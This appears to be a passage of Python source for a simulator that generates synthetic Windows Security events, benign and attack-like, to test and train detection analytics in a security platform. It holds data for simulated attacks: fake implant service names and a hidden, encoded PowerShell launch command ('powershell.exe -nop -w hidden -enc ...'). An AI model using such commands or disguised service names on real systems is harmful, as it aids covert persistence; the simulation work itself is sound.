        for group, (name, lines) in threats.items():
            labelled.add(group)
            if not _put_backpressured(_threat_queue, (name, lines), stop_event):
                return
        for line in benign:
            if not _put_backpressured(_output_queue, line, stop_event):
                return

# Worker threads used to swallow every exception, so a generator that raised on
# every call simply produced nothing -- no log line, no counter, no clue.  These
# run in a loop, so failures are counted and reported at most once per interval
# per worker rather than on every tick.
_worker_errors: dict = {}
_WORKER_WARN_EVERY_S = 60.0

# Threat labels now travel with the threat itself on _threat_queue; _status_queue is
# advisory only (get_status_events), bounded, and drops when nobody reads it.
# Observers should use this non-destructive ring (get_recent_threats).
_recent_threats: collections.deque = collections.deque(maxlen=25)


# Rate limiting is GLOBAL per kind, not per worker.  There is one worker per
# workstation -- hundreds of them -- so a per-worker window meant a saturated
# output queue printed once per worker and buried the console.  Counts stay
# per-worker (the health check reports the worst offender); only the printing
# is aggregated.
_worker_warn_last = {"error": 0.0, "drop": 0.0}


def _note_worker_error(where, exc, dropped=False):
    now = time.time()
    kind = "drop" if dropped else "error"
    with _STATE_LOCK:
        rec = _worker_errors.setdefault(
            where, {"count": 0, "drops": 0, "last": None})
        if dropped:
            rec["drops"] += 1
        else:
            rec["count"] += 1
            rec["last"] = f"{type(exc).__name__}: {exc}"[:200]
        due = now - _worker_warn_last[kind] >= _WORKER_WARN_EVERY_S
        if due:
            _worker_warn_last[kind] = now
        tot_err = sum(v["count"] for v in _worker_errors.values())
        tot_drop = sum(v["drops"] for v in _worker_errors.values())
        n_workers = sum(1 for v in _worker_errors.values()
                        if (v["drops"] if dropped else v["count"]))
        last = rec["last"]
    if due:
        if dropped:
            print(f"[windows] output queue saturated — {tot_drop} event(s) dropped "
                  f"across {n_workers} worker(s); generation is outpacing the drain "
                  f"in generate_log()")
        else:
            print(f"[windows] generator errors — {tot_err} across {n_workers} "
                  f"worker(s); latest {where}: {last}")


def reset_state():
    """Reset module-level mutable state to its initial values.

    Called by the deterministic Training-Mode engine before a seeded run so that
    a long-lived process (e.g. the dashboard running both the morning bulk stage
    and the afternoon live stream) reproduces identical content each run instead
    of carrying over monotonic counters (RecordNumber, last threat time, etc.).
    """
    global last_threat_event_time, _BUILD_EVENT_OS_SUBTYPE, _orchestrator_started
    with _RECORD_LOCK:
        _RECORD_NUMBERS.clear()
        _RECORD_RESERVED.clear()
        _RECORD_NUMBERS_HERMETIC.clear()
    with _STATE_LOCK:
        _USER_SIDS.clear()
    with _release_cond:
        _release_heap.clear()           # scheduled-but-unreleased events of the last run
    last_threat_event_time = 0
    _BUILD_EVENT_OS_SUBTYPE = "Windows 10"
    _orchestrator_started = False


def _stable_user_sid(username: str) -> str:
    """Deterministic domain SID for a username (last-RID from hash)."""
    with _STATE_LOCK:
        sid = _USER_SIDS.get(username)
        if sid:
            return sid
        # Roster users carry their RID in config (user_profiles.*.sid_rid, assigned
        # collision-free by the local estate generator): 1100 + hash % 8,900 gave ~1,400
        # of 5,000 users someone else's SID. Identities outside the roster keep the hash.
        rid = _user_rid(username)
        if rid is None:
            h = hashlib.sha1(username.encode()).digest()
            rid = 1100 + (int.from_bytes(h[:4], "big") % 8_900)
        sid = f"{_SYNTH_DOMAIN_SID}-{rid}"
        _USER_SIDS[username] = sid
        return sid


def _win_ip(ip) -> str:
    """Render an IP address the way Windows writes the Kerberos IpAddress field.

    Windows shows IPv4 peers IPv4-mapped (``::ffff:a.b.c.d``), while genuine IPv6
    addresses (``::1``, ``2001:db8::1``) and values that are already mapped are
    written verbatim. Callers used to prepend ``::ffff:`` unconditionally, which
    double-prefixed an already-mapped override to ``::ffff:::ffff:a.b.c.d``.
    """
    if not ip or ip == "-":
        return "-"
    s = str(ip)
    if s.startswith("::ffff:") or ":" in s:
        return s
    return f"::ffff:{s}"


def _local_admin_sid(hostname: str) -> str:
    """Deterministic machine-local SID for the built-in Administrator (RID 500).

    A domain-joined box's local Administrator is S-1-5-21-<machine SID>-500,
    which is a *different* SID from the domain account of the same name. The
    three sub-authorities are derived from the hostname so every host keeps a
    stable, distinct machine SID.
    """
    h = hashlib.sha1(hostname.upper().encode()).digest()
    a = int.from_bytes(h[0:4], "big") & 0x7FFFFFFF
    b = int.from_bytes(h[4:8], "big") & 0x7FFFFFFF
    c = int.from_bytes(h[8:12], "big") & 0x7FFFFFFF
    return f"S-1-5-21-{a}-{b}-{c}-500"


# --- Record numbers that never go backwards --------------------------------------------
# A real host's Security log RecordNumber only ever increases. These used to be reseeded
# with random.randint(50_000, 500_000) on every restart, so a restart could drop a host
# back into a range it had already used -- and the tenant stores ~13.5% fewer Windows
# events than the broker accepts (measured 2026-10-06), uniformly across event types, while
# brand-new test hosts and a real Windows host on the same broker lose nothing. Reuse of
# (host, record id) is the leading explanation; persisting the counter tests it.
#
# IDs are taken in RESERVED BLOCKS from state/windows_record_numbers.json under a lock
# shared between processes (the simulator and a sweep script can run at once): a process
# claims the next block before using any of it, so concurrent processes get disjoint
# ranges and a crash leaves a harmless gap, never a reuse. A host seen for the first time
# starts at >= 1e9, above anything the old random seeding plus days of use could reach.
_RECORD_STATE_PATH = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                                  "state", "windows_record_numbers.json")
_RECORD_BLOCK = 10_000
_RECORD_FIRST_SEED = 1_000_000_000
_RECORD_RESERVED: dict[str, int] = {}      # host -> end of the block THIS process holds
# Record numbers have their own lock. They used to share _STATE_LOCK, which every worker
# takes for SIDs, open sessions and fail counts, so the releaser -- the one thread that
# numbers worker events, once per event -- queued behind 265 workers for each id.
_RECORD_LOCK = threading.Lock()


class _StateFileLock:
    """Cross-process lock: an O_EXCL lock file, broken if it outlives a crash."""

    def __init__(self, path, stale_after=15.0):
        self.path, self.stale_after = path + ".lock", stale_after

    def __enter__(self):
        os.makedirs(os.path.dirname(self.path), exist_ok=True)
        deadline = time.time() + 30
        while True:
            try:
                os.close(os.open(self.path, os.O_CREAT | os.O_EXCL | os.O_WRONLY))
                return self
            except FileExistsError:
                try:
                    if time.time() - os.path.getmtime(self.path) > self.stale_after:
                        os.remove(self.path)       # holder died mid-reservation
                        continue
                except OSError:
                    continue
                if time.time() > deadline:
                    raise TimeoutError(f"record-number lock held too long: {self.path}")
                time.sleep(0.01)

    def __exit__(self, *exc):
        try:
            os.remove(self.path)
        except OSError:
            pass


def _reserve_missing_blocks(hosts):
    """Reserve blocks for every host in *hosts* that has none yet, in ONE state-file
    write. Hosts first seen by the releaser used to reserve one by one (a lock file and
    a JSON rewrite each), 265 of them on a fresh start."""
    if _in_hermetic_run():
        return
    with _RECORD_LOCK:
        need = [h for h in hosts if h and h not in _RECORD_RESERVED]
        if len(need) < 2:
            return                       # _next_record_number handles a single host
        with _StateFileLock(_RECORD_STATE_PATH):
            try:
                with open(_RECORD_STATE_PATH, encoding="utf-8") as f:
                    state = json.load(f)
            except (OSError, ValueError):
                state = {}
            starts = {}
            for host in need:
                saved = state.get(host)
                start = int(saved) if saved is not None else _RECORD_FIRST_SEED + random.randint(0, 50_000_000)
                cur = _RECORD_NUMBERS.get(host)
                if cur is not None:
                    start = max(start, cur)
                state[host] = start + _RECORD_BLOCK
                starts[host] = start
            tmp = _RECORD_STATE_PATH + f".{os.getpid()}.tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(state, f)
            for attempt in range(40):
                try:
                    os.replace(tmp, _RECORD_STATE_PATH)
                    break
                except PermissionError:
                    if attempt == 39:
                        raise
                    time.sleep(0.025)
        for host, start in starts.items():
            _RECORD_RESERVED[host] = start + _RECORD_BLOCK
            _RECORD_NUMBERS[host] = start


def _reserve_record_block(host, cur):
    """Claim the next block of record numbers for `host`; returns the id before it."""
    with _StateFileLock(_RECORD_STATE_PATH):
        try:
            with open(_RECORD_STATE_PATH, encoding="utf-8") as f:
                state = json.load(f)
        except (OSError, ValueError):
            state = {}
        saved = state.get(host)
        start = int(saved) if saved is not None else _RECORD_FIRST_SEED + random.randint(0, 50_000_000)
        if cur is not None:
            start = max(start, cur)
        state[host] = start + _RECORD_BLOCK
        tmp = _RECORD_STATE_PATH + f".{os.getpid()}.tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(state, f)
        # On Windows, replacing a file another process holds open (Defender or the
        # search indexer scanning the copy just written) fails with WinError 5 for a
        # few milliseconds. Seen once in ~23k events; retry rather than fail the event.
        for attempt in range(40):
            try:
                os.replace(tmp, _RECORD_STATE_PATH)
                break
            except PermissionError:
                if attempt == 39:
                    raise
                time.sleep(0.025)
    _RECORD_RESERVED[host] = start + _RECORD_BLOCK
    return start


_RECORD_NUMBERS_HERMETIC: dict[str, int] = {}


def _in_hermetic_run():
    try:
        from modules.session_utils import hermetic
    except ImportError:
        from session_utils import hermetic
    return hermetic()


def _next_record_number(host: str) -> int:
    """Monotonic RecordNumber per host, across restarts and concurrent processes.

    Inside a deterministic Training Mode run (session_utils.hermetic()) numbering is the
    original seeded, in-memory scheme instead, so the same seed reproduces the same ids
    -- and the live, persistent counters are never touched by a training run."""
    if _deferring():                    # worker thread: the releaser assigns it later
        return _RID_PENDING + host
    if _in_hermetic_run():
        with _RECORD_LOCK:
            cur = _RECORD_NUMBERS_HERMETIC.get(host)
            if cur is None:
                cur = random.randint(50_000, 500_000)
            cur += 1
            _RECORD_NUMBERS_HERMETIC[host] = cur
            return cur
    with _RECORD_LOCK:
        cur = _RECORD_NUMBERS.get(host)
        if cur is None or cur >= _RECORD_RESERVED.get(host, -1):
            cur = _reserve_record_block(host, cur)
        cur += 1
        _RECORD_NUMBERS[host] = cur
        return cur


def _new_logon_id() -> str:
    """Produce a hex logon-id string like '0x3e7' / '0xa35fa'."""
    return "0x" + format(random.randint(0x10000, 0xFFFFFF), "x")


def _new_logon_guid() -> str:
    """UUID in the braced form Windows uses."""
    return "{" + str(uuid.uuid4()) + "}"


def _ticket_hash() -> str:
    """Base64(SHA-256) ticket hash, as the Jan-2025-CU 4768/4769 events log Request/ResponseTicketHash."""
    return base64.b64encode(hashlib.sha256(uuid.uuid4().bytes).digest()).decode()


def _format_logon_ip(ip, logon_type):
    """Format IpAddress the way real Windows 4624/4625 events do."""
    if logon_type not in (3, 10):
        if logon_type in (2, 7):
            return random.choice(["127.0.0.1", "::1"])
        return "-"
    if not ip or ip == "-":
        return "-"
    if ":" in str(ip):
        return ip
    return ip


def _iso_ts(t: float = None) -> str:
    """Windows-native ISO8601 timestamp with sub-microsecond precision."""
    if t is None:
        t = time.time()
    dt = datetime.fromtimestamp(t, tz=timezone.utc)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond:06d}000Z"


def _parse_iso_ts(s: str) -> float:
    """Inverse of _iso_ts (sub-microsecond digits dropped)."""
    dt = datetime.strptime(s[:26], "%Y-%m-%dT%H:%M:%S.%f").replace(tzinfo=timezone.utc)
    return dt.timestamp()


_ISO_TS_RE = re.compile(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{9}Z")   # _iso_ts output


def _end_by_now(events, now=None):
    """Rebase a built sequence so its LAST event lands at or just before now.

    Multi-step generators start at time.time() and add random gaps (dwell, process
    lifetime, per-account pacing), so their tail used to carry a time_created minutes
    ahead of wall clock -- something no real WEC source ships, and which skews any
    time-windowed correlation. Every event shifts back by the same amount, so the gaps
    between them are unchanged. Sequences already ending in the past are left alone.
    """
    if not events:
        return events
    if not isinstance(events, list):                       # one record
        return _end_by_now([events], now)[0]
    now = now or time.time()
    recs = [json.loads(e) if isinstance(e, str) else e for e in events]
    times = [_parse_iso_ts(r["time_created"]) for r in recs if r.get("time_created")]
    if not times or max(times) <= now:
        return events
    delta = max(times) - now + random.uniform(0.2, 3.0)
    # Every timestamp the sequence generated moves with it -- time_created AND event-data
    # times rendered into the fields and message (PasswordLastSet on 4720/4741, ...), or
    # those would be left seconds ahead of the event that set them. Older values (account
    # creation dates, prior logons) predate the sequence and stay put.
    lo = min(times) - 1.0

    def shift(m):
        t = _parse_iso_ts(m.group(0))
        return _iso_ts(t - delta) if t >= lo else m.group(0)

    out = []
    for e, r in zip(events, recs):
        s = _ISO_TS_RE.sub(shift, json.dumps(r))
        out.append(s if isinstance(e, str) else json.loads(s))
    return out


def _ending_by_now(fn):
    """Wrap a (config, session_context) generator so its output passes _end_by_now.
    Applied to every entry of _BENIGN_GENERATORS / _THREAT_GENERATORS and to the
    scenario dispatch, so no current or future generator can ship future events."""
    @functools.wraps(fn)
    def run(config, session_context):
        return _end_by_now(fn(config, session_context))
    return run


# Configuration helpers

def _cf(config):
    """Shorthand — read this module's block from config.json with safe defaults."""
    return config.get(CONFIG_KEY, {}) or {}


def _get_domain(config):
    return _cf(config).get("domain_name", "EXAMPLECORP")


def _get_dns_domain(config):
    return _cf(config).get("dns_domain", "examplecorp.local")


# Set by a workstation worker while it generates for a new hire: that user's site DC
# (session_utils.site_dc). Base-estate hosts, the DC worker and threats leave it unset
# and keep the configured DC, so the tenant's existing DC baselines stay where they are.
_DC_TLS = threading.local()


def _get_dc_hostname(config):
    """Synthetic DC hostname used for DC-originated events (4740/4768/4769/4771/4776)."""
    site = getattr(_DC_TLS, "dc", None)
    if site:
        return _fqdn(site, config)
    return _cf(config).get("domain_controller_hostname", "DC01.examplecorp.local")


def _get_dc_short(config):
    return _get_dc_hostname(config).split(".")[0].upper()


def _get_spoof_dc_fqdn(config):
    """FQDN of a domain controller the tenant's identity graph actually knows.

    The dNSHostName analytics ("Suspicious dNSHostName attribute change to DC
    name" and "Suspicious account attribute modification that matches that of a
    sensitive machine account") match the new value against real DC assets. A
    synthetic name that merely *looks* like a DC (DC01.examplecorp.local) never
    matches, so the spoof has to name a DC that exists in the graph.
    """
    return (_cf(config).get("spoof_dc_fqdn")
            or "ExampleCorp-DC1.corp.examplecorp.com")


def _domain_dn(config):
    """Base distinguished name for the simulated AD domain (DC=corp,DC=local)."""
    return ",".join(f"DC={p}" for p in _get_dns_domain(config).split("."))


def _fqdn(hostname, config):
    """Ensure a hostname is fully qualified — real Windows events always use FQDNs."""
    if "." in hostname:
        return hostname
    return f"{hostname}.{_get_dns_domain(config)}"


def _get_os_subtype(config):
    return _cf(config).get("os_subtype", "Windows 10")


def _get_windows_users(session_context):
    """Filter session_context down to users whose primary device is Windows.

    Returns a list of user_info dicts (from get_user_by_name) whose os_type is
    "Windows".  This is the authoritative population this module operates on.
    """
    if not session_context:
        return []
    windows_users = []
    for uname, prof in session_context.items():
        if not _is_onboarded(uname):
            continue          # a new hire before their start date has no activity yet
        if (prof.get("primary_os_type") or "").lower() == "windows":
            info = get_user_by_name(session_context, uname)
            if info and info.get("hostname"):
                windows_users.append(info)
    return windows_users


def _pick_windows_user(session_context):
    """Return a random user_info for a user with a Windows primary device.
    With monthly rotation on, mostly from this month's active subset; a newly active user
    sometimes works at a colleague's workstation (a first-seen host for them)."""
    users = _get_windows_users(session_context)
    if not users:
        return None
    if not _rotation_enabled():
        return random.choice(users)
    u = random.choice(_rotation_pool(users, key=lambda x: x["username"]))
    return _novelty_desk(u, users)


def _novelty_desk(u, users):
    """Monthly rotation: a newly active user with a host novelty logs on, now and then, to
    one colleague's workstation (same department when possible, fixed for the month) --
    the user's identity on that colleague's host, IP and OS."""
    nv = _novelty_for(u["username"])
    if not nv or not nv["host"] or random.random() >= _novelty_host_prob():
        return u
    others = [x for x in users if x["username"] != u["username"] and x.get("hostname")]
    peers = [x for x in others if x.get("department") == u.get("department")] or others
    if not peers:
        return u
    peers.sort(key=lambda x: x["username"])
    desk = peers[(nv["seed"] >> 32) % len(peers)]
    out = dict(u)
    for k in ("ip", "hostname", "os_type", "os_version", "device_type"):
        out[k] = desk.get(k)
    return out


def _get_threat_interval(threat_level, config):
    if threat_level == "Benign Traffic Only":
        return 86400 * 365
    levels = config.get("threat_generation_levels", {})
    return levels.get(threat_level, 7200)


# Core event-record builder

def _build_event(event_id: int, computer: str, event_data: dict,
                 success: bool = True,
                 ts: float = None) -> dict:
    """Construct a record matching the microsoft_windows_raw dataset schema.

    Outputs all fields present in the dataset schema so that XSIAM modeling
    rules, correlation rules, and UEBA analytics can process the events the
    same way they process real XDR-agent or WEC-collected events.

    The _collector_* and _insert_time fields are populated by the HTTP
    collector infrastructure automatically — we don't need to supply those.
    """
    meta = _EVENT_META[event_id]
    if ts is None:
        ts = time.time()

    kw = _KW_AUDIT_SUCCESS if success else _KW_AUDIT_FAILURE

    ts_str = _iso_ts(ts)

    message = _format_message(event_id, event_data)

    ed_clean = {k: v for k, v in event_data.items() if v is not None}

    # LSASS has one PID for the life of the boot; only the thread varies. Per HOST,
    # though -- see _lsass_pid.
    _pid_hex, proc_pid = _lsass_pid(computer)      # stable: LSASS wrote this record
    proc_tid = str(random.randint(500, 15000))     # varies: LSASS is multithreaded

    # Keep the invariant the original global pin existed to guarantee: when the
    # logon-requesting process in EventData IS lsass, its ProcessId must be the same
    # PID this record reports in <Execution ProcessID>, and one PID must never name
    # two executables. Enforced here, the single place that knows both the host and
    # the event data, rather than at each of the three tables that emit an lsass PID.
    _pname = str(ed_clean.get("ProcessName", ""))
    if _pname.lower().endswith("lsass.exe") and ed_clean.get("ProcessId"):
        ed_clean["ProcessId"] = _pid_hex

    # The process that generates Security Auditing events is lsass.exe
    lsass_path = "C:\\Windows\\System32\\lsass.exe"
    lsass_name = "lsass.exe"

    record = {
        # --- Fields matching the microsoft_windows_raw dataset schema ---
        "event_id":          str(event_id),
        "provider_name":     meta.get("provider_name", _PROVIDER_NAME),
        "provider_guid":     meta.get("provider_guid", _PROVIDER_GUID),
        "channel":           meta.get("channel", _CHANNEL),
        "computer_name":     computer,
        "host_name":         computer,
        "time_created":      ts_str,
        "message":           message,
        "keywords":          meta.get("keywords", kw),
        **({"rendering_provider": meta["rendering_provider"],
            "rendering_keyword": meta["rendering_keyword"]}
           if "rendering_provider" in meta else {}),
        "log_level":         "Information",
        "event_result":      "success" if success else "failure",
        "event_action":      meta["category"],
        "task":              meta["task"],
        "opcode":            "Info",
        "op_code":           "0",
        "version":           str(meta["version"]),
        "os_subtype":        _BUILD_EVENT_OS_SUBTYPE,
        "record_id":         str(_next_record_number(computer)),
        "activity_id":       "",
        "process_pid":       proc_pid,
        "process_thread_id": proc_tid,
        "process_name":      lsass_name,
        "process_path":      lsass_path,
        "process_cmd":       "",
        "process_md5":       "",
        "process_sha256":    "",
        "event_data":        ed_clean,
        "user": {
            "name":       ed_clean.get("SubjectUserName", ""),
            "domain":     ed_clean.get("SubjectDomainName", ""),
            "identifier": ed_clean.get("SubjectUserSid", ""),
            "type":       _user_type(ed_clean.get("SubjectUserSid", ""),
                                     ed_clean.get("SubjectUserName", "")),
        },
        "user_data": {
            "SubjectDomainName": ed_clean.get("SubjectDomainName", ""),
            "SubjectUserName":   ed_clean.get("SubjectUserName", ""),
        },
    }

    return record


def _user_type(sid: str, username: str = "") -> str:
    """Derive user type from SID/username for the top-level 'user' object."""
    if username.endswith("$"):
        return "Computer"
    if sid in (_SID_SYSTEM, "S-1-5-18", "S-1-5-19", "S-1-5-20"):
        return "Service"
    return "User"


# Windows Event XML renderer (for WEC transport)

_EVENT_NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def _render_event_xml(event: dict) -> str:
    """Render a _build_event() dict as native Windows Event XML.

    Produces the <Event> XML that WEC/WEF natively transports and that
    XSIAM's microsoft_windows_raw parser ingests.  Requires lxml for
    proper namespace prefix control.
    """
    if not _HAS_LXML:
        raise RuntimeError(
            "lxml is required for WEC transport. Install with: pip install lxml"
        )

    E = _etree.Element
    SE = _etree.SubElement

    root = E("Event", xmlns=_EVENT_NS)

    # -- <System> --
    system = SE(root, "System")

    provider = SE(system, "Provider")
    provider.set("Name", event.get("provider_name", ""))
    # Classic (message-file) sources such as MSExchange CmdletLogs carry no provider GUID.
    if event.get("provider_guid", "") or "provider_guid" not in event:
        provider.set("Guid", event.get("provider_guid", ""))

    eid_el = SE(system, "EventID")
    eid_el.text = str(event.get("event_id", "0"))
    # Classic (pre-Crimson) providers such as the Service Control Manager carry the
    # high word of the message ID as Qualifiers (7045: Qualifiers='16384').
    if event.get("event_qualifiers"):
        eid_el.set("Qualifiers", str(event["event_qualifiers"]))
    SE(system, "Version").text = str(event.get("version", "0"))

    # Level: 0 for audit events (both success and failure). Non-Security channels
    # (e.g. PowerShell/Operational 4104 = Verbose, 5) pass their own "level_num".
    SE(system, "Level").text = str(event.get("level_num", "0"))

    SE(system, "Task").text = str(event.get("task", "0"))
    SE(system, "Opcode").text = str(event.get("op_code", "0"))

    kw = event.get("keywords", _KW_AUDIT_SUCCESS)
    SE(system, "Keywords").text = kw

    tc = SE(system, "TimeCreated")
    tc.set("SystemTime", event.get("time_created", ""))

    SE(system, "EventRecordID").text = str(event.get("record_id", "0"))

    corr = SE(system, "Correlation")
    activity = event.get("activity_id", "")
    if activity:
        corr.set("ActivityID", activity)

    exe = SE(system, "Execution")
    exe.set("ProcessID", str(event.get("process_pid", "0")))
    exe.set("ThreadID", str(event.get("process_thread_id", "0")))

    SE(system, "Channel").text = event.get("channel", "Security")
    SE(system, "Computer").text = event.get("computer_name", "")
    # Security-channel audit events carry no UserID here on real Windows (the user is in
    # EventData), so the element stays empty by default. Operational channels such as
    # PowerShell/Operational 4104 do record the running user's SID; a record supplies it
    # as "security_user_id".
    sec = SE(system, "Security")
    if event.get("security_user_id"):
        sec.set("UserID", str(event["security_user_id"]))

    # -- <EventData> --
    ed = event.get("event_data", {})
    if ed:
        event_data_el = SE(root, "EventData")
        # Classic (message-file) sources such as MSExchange CmdletLogs write positional
        # <Data> elements with no Name; a record carries those as a list.
        items = ((None, v) for v in ed) if isinstance(ed, list) else ed.items()
        for name, value in items:
            data_el = SE(event_data_el, "Data")
            if name is not None:
                data_el.set("Name", name)
            data_el.text = str(value) if value is not None else ""

    # -- <RenderingInfo> --
    # Keep the CRLF the message templates use. Real Windows events carry CRLF in
    # RenderingInfo/Message, and several analytics parse that text with
    # \r\n-anchored regexes -- e.g. "Possible Kerberos relay attack" extracts
    # "Logon Type", "Source Network Address" and the New Logon "Security ID"
    # from action_evtlog_message (verified: real XDR-agent 4624 messages hold
    # 58 CRLF / 0 bare LF).
    #
    # XSIAM's Windows event parser then collapses every "\r\n" to "\n" in a
    # single pass, on BOTH the WEC and the Cribl receiver paths (proven
    # 2026-11-15: a marker event sent through each landed with 0 CRLF, and the
    # raw XML still held &#13;). A literal CR in XML text is also normalised to
    # LF, so lxml has to escape it as &#13;.
    #
    # Therefore the CR is doubled here: "\r\r\n" collapses to "\r\n" under that
    # one-pass replacement and the stored message keeps real CRLF. Verified end
    # to end -- a 4624 rendered with this encoding landed in the tenant with 59
    # CRLF / 0 bare LF, and all four relay regexes matched.
    msg = event.get("message", "")
    if msg:
        msg = msg.replace("\r\n", "\r\r\n")
        ri = SE(root, "RenderingInfo")
        ri.set("Culture", "en-US")
        SE(ri, "Message").text = msg
        SE(ri, "Level").text = event.get("log_level", "Information")
        SE(ri, "Task").text = event.get("event_action", "")
        SE(ri, "Opcode").text = event.get("opcode", "Info")
        SE(ri, "Channel").text = event.get("channel", "Security")
        SE(ri, "Provider").text = event.get("rendering_provider",
                                            "Microsoft Windows security auditing.")
        kw_el = SE(ri, "Keywords")
        # Security events are audit success/failure; other channels (PowerShell) carry
        # no audit keyword, signalled by "rendering_keyword": None.
        kw_text = event.get("rendering_keyword",
                            "Audit Success" if event.get("event_result") == "success"
                            else "Audit Failure")
        if kw_text:
            SE(kw_el, "Keyword").text = kw_text

    xml_str = _etree.tostring(root, encoding="unicode", xml_declaration=False)
    # Windows writes single-quoted attributes. Rewrite quotes inside tags only: lxml
    # escapes < and > in text, so a tag is always a clean <...> span, while event text
    # (a 4103 ParameterBinding name="x", a command line /p:x="y") keeps its own quotes.
    xml_str = re.sub(r'<[^<>]*>',
                     lambda t: re.sub(r'="([^"]*)"', lambda m: "='" + m.group(1) + "'",
                                      t.group(0)),
                     xml_str)
    return xml_str


def cribl_record(payload):
    """One event as the Cribl receiver gets it: the <Event> XML a Cribl WEF source carries
    (the Cortex docs require XML event format), the same bytes WEC delivers. Already
    rendered XML passes through."""
    if isinstance(payload, str):
        if payload.lstrip().startswith("<"):
            return payload
        payload = json.loads(payload)
    return _render_event_xml(payload)


# Per-EventID constructors

def _build_4624(user_info, config, *, logon_type=2, auth_pkg=None,
                workstation_override=None, ip_override=None,
                target_logon_id=None, logon_guid=None, ts=None,
                elevated=False, domain_override=None,
                target_sid_override=None) -> dict:
    """4624 – An account was successfully logged on (emitted by the endpoint).

    `domain_override`: TargetDomainName to use instead of the config AD domain.
    For a LOCAL (non-domain) box account, the logon "domain" is the computer's own
    name — pass it so the synthetic identity matches how XSIAM resolves that local
    account (netbios = the host), which the IP<->user binding needs to line up with
    the endpoint case.

    `target_sid_override`: TargetUserSid to emit instead of the hash-derived
    domain SID. Needed when the logon is a *machine-local* account (e.g. the
    built-in Administrator, S-1-5-21-<machine>-500) rather than a domain user."""
    domain = domain_override or _get_domain(config)
    computer = _fqdn(workstation_override or user_info["hostname"], config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    port = str(random.randint(49152, 65535))

    if auth_pkg is None:
        # LogonType 2/7/11/12/13 → Negotiate (Kerberos or NTLM fallback)
        # LogonType 3/10 → mostly Kerberos, occasionally NTLM
        if logon_type in (2, 7, 11, 13):
            auth_pkg = _NEG_PACKAGE
        elif logon_type in (3, 10):
            auth_pkg = random.choice([_KRB_PACKAGE, _KRB_PACKAGE, _KRB_PACKAGE, _NTLM_PACKAGE_SHORT])
        else:
            auth_pkg = _NEG_PACKAGE

    if auth_pkg == _NTLM_PACKAGE_SHORT:
        lm_pkg = random.choice(["NTLM V2", "NTLM V1"])
        key_len = random.choice(["128", "0"])
    else:
        lm_pkg = "-"
        key_len = "0"

    _lt_cat = {2: "interactive", 3: "network", 4: "service", 5: "service",
               7: "unlock", 10: "remote", 11: "cached",
               12: "remote", 13: "cached"}.get(logon_type, "interactive")

    if auth_pkg == _KRB_PACKAGE:
        lp_name = "Kerberos"
    elif auth_pkg == _NTLM_PACKAGE_SHORT:
        lp_name = "NtLmSsp "
    elif auth_pkg == _NEG_PACKAGE:
        lp_name = random.choice(["User32 ", "Advapi  ", "Negotiate"])
    else:
        lp_name = random.choice(_LOGON_PROCESS_NAMES.get(_lt_cat, ["User32"]))
    proc_id, proc_name = random.choice(
        _LOGON_PROCESSES_BY_TYPE.get(_lt_cat, _LOGON_PROCESSES_DEFAULT))

    target_logon_id = target_logon_id or _new_logon_id()
    logon_guid = logon_guid or _new_logon_guid()

    # Subject context depends on logon type:
    #   Type 3/10 (network/remote): NULL SID, empty name — auth hasn't bound a
    #     local identity yet, the Subject fields reflect the anonymous listener.
    #   All others (interactive/service/unlock/batch): SYSTEM / machine$ — the
    #     local system brokered the logon on behalf of the arriving user.
    if logon_type in (3, 10):
        subj_sid = _SID_ANON
        subj_name = "-"
        subj_domain = "-"
    else:
        subj_sid = _SID_SYSTEM
        subj_name = computer.split(".")[0].upper() + "$"
        subj_domain = domain

    if logon_type in (3, 10) and auth_pkg == _KRB_PACKAGE:
        _wks_name = "-"
    elif logon_type in (2, 3, 7, 10, 11):
        _wks_name = computer.split(".")[0].upper()
    else:
        _wks_name = "-"

    event_data = {
        "SubjectUserSid":            subj_sid,
        "SubjectUserName":           subj_name,
        "SubjectDomainName":         subj_domain,
        "SubjectLogonId":            "0x0" if logon_type in (3, 10) else "0x3e7",
        "TargetUserSid":             target_sid_override or _stable_user_sid(user_info["username"]),
        "TargetUserName":            user_info["username"],
        "TargetDomainName":          domain,
        "TargetLogonId":             target_logon_id,
        "LogonType":                 str(logon_type),
        "LogonProcessName":          lp_name,
        "AuthenticationPackageName": auth_pkg,
        "WorkstationName":           _wks_name,
        "LogonGuid":                 logon_guid if auth_pkg == _KRB_PACKAGE else "{00000000-0000-0000-0000-000000000000}",
        "TransmittedServices":       "-",
        "LmPackageName":             lm_pkg,
        "KeyLength":                 key_len,
        "ProcessId":                 proc_id,
        "ProcessName":               proc_name,
        "IpAddress":                 _format_logon_ip(ip, logon_type),
        "IpPort":                    port if logon_type in (3, 10) else ("0" if logon_type in (2, 7, 11) else "-"),
        "ImpersonationLevel":        "%%1833",
        "RestrictedAdminMode":       ("Yes" if random.random() < 0.1 else "-") if logon_type == 10 else "-",
        "TargetOutboundUserName":    "-",
        "TargetOutboundDomainName":  "-",
        "VirtualAccount":            "%%1843",   # "No"
        "TargetLinkedLogonId":       _new_logon_id() if elevated else "0x0",
        "ElevatedToken":             "%%1842" if elevated else "%%1843",  # Yes / No
    }

    # Remember open session so logoff emitters can correlate
    with _STATE_LOCK:
        _OPEN_SESSIONS.setdefault(computer, []).append({
            "logon_id":       target_logon_id,
            "target_user_sid": event_data["TargetUserSid"],
            "target_user_name": event_data["TargetUserName"],
            "target_domain": domain,
            "logon_type":    logon_type,
            "ip":            ip,
            "computer":      computer,
            "workstation":   event_data["WorkstationName"],
            "start":         ts or time.time(),
            "auth_package":  auth_pkg,
            "logon_guid":    logon_guid,
        })
        # a success clears the failure streak
        _FAIL_COUNTS[user_info["username"]] = 0

    return _build_event(
        4624, computer, event_data, success=True, ts=ts,
    )


_IMPLANT_SERVICE_NAMES = [
    "WindowsUpdaterSvc", "NetSvcHost", "WinDefendHelper", "SysMonitorSvc",
    "MsEdgeUpdateX", "TelemetrySyncSvc", "AudioSrvHost", "WdiServiceHostX",
]
_IMPLANT_SERVICE_FILES = [
    "C:\\Windows\\Temp\\{n}.exe",
    "C:\\ProgramData\\{n}\\svc.exe",
    "C:\\Users\\Public\\{n}.exe",
    "%COMSPEC% /c powershell.exe -nop -w hidden -enc SQBFAFgAKA...",
    "C:\\Windows\\System32\\{n}.exe",
]


def _build_4697(config, *, computer, actor_user=None, actor_sid=None,
